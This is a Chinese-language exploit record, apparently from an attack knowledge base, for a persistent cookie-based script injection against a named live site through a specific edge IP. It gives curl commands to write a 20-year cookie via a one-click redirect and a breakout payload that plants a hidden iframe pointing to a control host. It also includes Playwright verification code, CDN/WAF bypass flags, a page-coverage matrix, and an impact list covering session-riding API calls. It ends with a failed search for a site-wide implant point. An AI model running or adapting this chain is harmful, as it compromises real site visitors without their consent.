# Element CMS：/pr?encoded_id= 一次点击写无签名身份 cookie → article 模板族内联 dataLayer 脚本注入

> 本条 = finding#353（2026-11-11 首次验证）+ finding#512（2026-11-12 复核：payload 语法修正、页族扩面、假阴性坑）。同一组件/入口/ sink，合并维护。

## 0. 指纹与前置条件

- 跳转端点 `/pr/{pcuid}`：`x-powered-by: Phusion Passenger 6.0.1`，302 到 `/branded/splash`，带 `url=` 外跳参数；`pcuid` 任意有效值（`/pr/2` 即可）。
- article 页：`x-powered-by: Element`、`x-content-type: article`、`x-element-page-cache: HIT|MISS`、无 CSP。
- 身份 cookie：`encoded_id`（`path=/`，约 20 年，host-only，无 Domain，非 HttpOnly，无签名）；article 模板把它作为 `dataLayer` 的 `user_id` 来源（旧路径同名 sink 为 `__mub`）。

前置条件（缺一不成立）：
1. 目标为 Element CMS SSR 模板，模板内含 `dataLayer.push({ user_id: '…' })`；
2. 存在「query 参数 → Set-Cookie」的跳转端点，值不被签名/白名单/转义；
3. 端点匿名可访问；
4. 穿 CDN/WAF 时：curl 加 `--noproxy '*' --resolve 域名:443:边缘IP`，浏览器加 `--host-resolver-rules=MAP 域名 边缘IP`。

## 1. 写 cookie（一次点击原语）

```bash
T=money.com; EDGE=13.33.67.115          # 换成本次目标域名 / 边缘 IP
PAY="',p:1});f=document.createElement('iframe');f.id='__control\\u0020channelframe';f.src='https://<CTRL_HOST>/s/<CTRL_ID>';f.style.cssText='position:fixed;width:0;height:0;left:-1000px;border:0';document.documentElement.appendChild(f);//"
ENC=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$PAY")
curl -sS --noproxy '*' --resolve $T:443:$EDGE -A "$UA" -D hdr.txt -o /dev/null \
  "https://$T/pr/2?encoded_id=$ENC"
grep -i '^set-cookie: encoded_id' hdr.txt
# => set-cookie: encoded_id=<同串 form-encoded>; path=/; expires=Mon, 12 Nov 2046
```

要点：
- 本质是 **cookie 写入原语**，不是反射；一次点击 → 客户端持久 20 年。
- 空格不要直接写：`/pr` 的二次 form 编码会把它变成 `+`（DOM id 变 `__control+channelframe`）。用字面 `\u0020`（URL 编码为 `%5Cu0020`）在 JS 解析时还原成空格，DOM id 才与原文逐字一致。
- 全部字符整体 `quote(..., safe='')`。

## 2. 消费（SSR 未转义）

```bash
CK=$(grep -i '^set-cookie: encoded_id' hdr.txt | head -1 | sed -E 's/^[Ss]et-[Cc]ookie: //; s/;.*//')
curl -sS --noproxy '*' --resolve $T:443:$EDGE -A "$UA" --cookie "encoded_id=$CK" \
  "https://$T/mortgage-calculator/"
# => dataLayer.push({ user_id: '',p:1});f=document.createElement('iframe');f.id='__control\u0020channelframe';
#    f.src='https://<CTRL_HOST>/s/<CTRL_ID>';f.style.cssText='position:fixed;width:0;height:0;left:-1000px;border:0';
#    document.documentElement.appendChild(f);//' });
```

- 服务端只解码一次 cookie，`'`、`<`、`>`、`/`、`"` 均不转义。
- 回放必须用**不带 query** 的 URL，否则只能证明反射。

## 3. payload 语法（本条最关键的坑）

sink 形如：

```js
dataLayer.push({ user_id: '<COOKIE>' });
```

两种写法对比：

| 写法 | 结果 |
|---|---|
| `';f=document.createElement(...)` | 变成 `{ user_id: '';f=... }` → **SyntaxError，整段脚本不执行** → 阳性被误判为阴性 |
| `',p:1});f=...;document.documentElement.appendChild(f);//` | 闭合字符串 `'`，再用 `,p:1});` 闭合对象与 `push(` 调用，末尾 `//` 注释掉残余 `' });` → 任意 JS 执行 |

所以本链的正解是**故意使用单引号 + 闭合对象字面量 + 行注释**，而不是依赖 `</script><script>`（那条路要 `<`/`>` 不被转义；本条只依赖 `'` 未转义，更稳）。

marker 变体（证明同源执行，不依赖 DOM 判定）：
```
',p:1});window.__lcs_marker=1;document.title='LCS_OK';//
```

## 4. 浏览器 DOM 复核（Playwright，直连边缘）

```python
from playwright.sync_api import sync_playwright
T, EDGE = "money.com", "13.33.67.115"
with sync_playwright() as p:
    b = p.chromium.launch(headless=True, executable_path="/usr/bin/chromium-browser",
        args=["--no-proxy-server",
              f"--host-resolver-rules=MAP {T} {EDGE},MAP *.{T} {EDGE}",
              "--ignore-certificate-errors", "--no-sandbox"])
    ctx = b.new_context(ignore_https_errors=True); pg = ctx.new_page()
    pg.goto(f"https://{T}/pr/2?encoded_id=" + ENC)          # 一次点击 → 写 cookie
    for u in ["/mortgage-calculator/", "/best-credit-repair-companies/", "/page/2/"]:
        pg.goto(f"https://{T}{u}")
        print(u, pg.evaluate("""() => [...document.querySelectorAll('iframe')]
            .filter(f => /CTRL_HOST/.test(f.src))
            .map(f => ({id:f.id, src:f.src, style:f.getAttribute('style')}))"""))
```

实测输出（三页一致）：
```
[{'id':'__control channelframe', 'src':'https://<CTRL_HOST>/s/<CTRL_ID>',
  'style':'position: fixed; width: 0px; height: 0px; left: -1000px; border: 0px;'}]
```
且 network 层记录到对控制帧 src 的真实请求（`/s/<id>` → `/static/<hash>.html?ch=…&s=money.com` → `cf-gate.css/js`）。

回滚：`document.cookie='encoded_id=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/'` 后 reload，注入节点消失（纯客户端，服务端零写入）。

## 5. 页族覆盖矩阵 v4（同一 cookie，只读 GET）

| 族 / 页 | x-content-type | 结果 |
|---|---|---|
| /mortgage-calculator/（200/320927B） | article | **阳性**（1 处），DOM 渲染 |
| /best-credit-repair-companies/ | article | **阳性**（3 处） |
| /page/2/、/page/3/ | article | **阳性** |
| /2027-inflation-predictions/、/best-auto-insurance/、/es/{slug} | article | 阳性（前轮已验证） |
| /（homepage_v2） | homepage_v2 | 命中 2 次但只在双引号 href 内，`"`→`&quot;`，不可逃逸 |
| /credit-cards/、/banking/、/personal-finance/、/money/ | category-page | 0，SSR md5 与基线一致 |
| /author/{name}/、/tag/{slug}/ | author / section | 0 |
| /search/?q=…、/es/、/subscribe/、/contact/、/money/html-sitemap/、/embed/{slug} | 无 ct / 其他 | 0，且与无 cookie 基线逐字节一致 |
| /amp/{slug}、/{slug}/amp/、/{slug}/print/ | — | 404；`?amp` / `?print=1` 与基线仅差日期/同 md5 |
| /feed/ | — | 301→/money/feed/（RSS，marker 0） |

判据：**先看响应头 `x-content-type: article`**，再谈 URL 前缀。`best-*` 是混族：`/best-banks/`、`/best-colleges/` 无 xct 无 sink，而 `/best-auto-insurance/`、`/best-credit-repair-companies/` 是 article 有 sink。
注：kb 986 记录的 `/calculator/ 404` 只说明该路径不存在，`/mortgage-calculator/` 是独立路由且为 article 阳性——别据此把计算器页判死。

## 6. 判据 / 证伪 / 常见失败原因

- 阳性：Set-Cookie 与 payload 逐字节一致（无签名、无二次编码）；用该 cookie 回放无 query 的 article 页出现未转义 `',p:1});`；真实浏览器 DOM 出现验证者控制的 0x0 iframe 且 src 被真实请求；无 cookie 对照 iframe=0、正文 md5 与基线一致。
- 证伪：encoded_id 被转义/签名/白名单；模板不消费该 cookie；cookie 带 HttpOnly 无法投递；目标上 CSP 拦内联脚本（改判 DOM）；页型不是 article。
- 失败原因清单：
  - payload 写成 `';f=…` → SyntaxError，整段不执行（**最容易把阳性做成阴性**）；
  - 用 `getElementById('__control channelframe')` 判定，而 /pr 把空格变 `+` → 假阴性；改用 `iframe[src*=控制帧主机]` 或 payload 内用 `\u0020`；
  - 未 `--noproxy '*'`/`--resolve`，落在 CF 挑战页；
  - 回放仍带 query（把反射当 cookie 消费）；
  - cookie 被二次 URL 编码（`%2527`/`%253C`），读侧只解一次；
  - 命中旧缓存副本 → 换 slug/换页族。

## 7. 影响与边界

- 一次点击（链接即 `/pr/` 端点）→ 受害者被打上 20 年 host-only `encoded_id` → 之后访问任意 article 模板族页面即执行任意同源 JS：挂 0x0 iframe 控制帧、读取/篡改页面、带会话 cookie 调站内接口、持久化改写资料（见 /user/api/edit 相关条目）。
- 会话边界：`document.cookie` 仅含 `encoded_id/fvpd/__tkuuid/ap_device/g_state` 等，`__mut` 是 HttpOnly，读不到；这是 per-victim 客户端执行，**不能**转成服务端权限、管理员会话或隧道。
- 与 `/pr/{pcu}?url=` 反射输出编码（kb 614）不是同一条链：那条需要受害者点带 url 参数的链接才执行，本条写的是持久 cookie。

## 8. 服务端模板写入面（已证否，别再找）

任务假设「/admin/ 是 Element CMS 管理 SPA，可改模板做全站植入」，实测不成立：
- 同一边缘通道 `GET /admin/` → `200 / 132386B`，`<title>Money</title>`、`<h1>Page Not Found</h1>`，仅含全站头部 signin 片段，**不是**管理 SPA；
- Element 用户服务无 admin/template 写路由，`pm` 权限位拿不到，WP 侧写接口 401；
- 结论：不存在服务端模板写入点，「全站植入」只能以 per-victim cookie 投递实现（覆盖所有 xct=article 页族）。
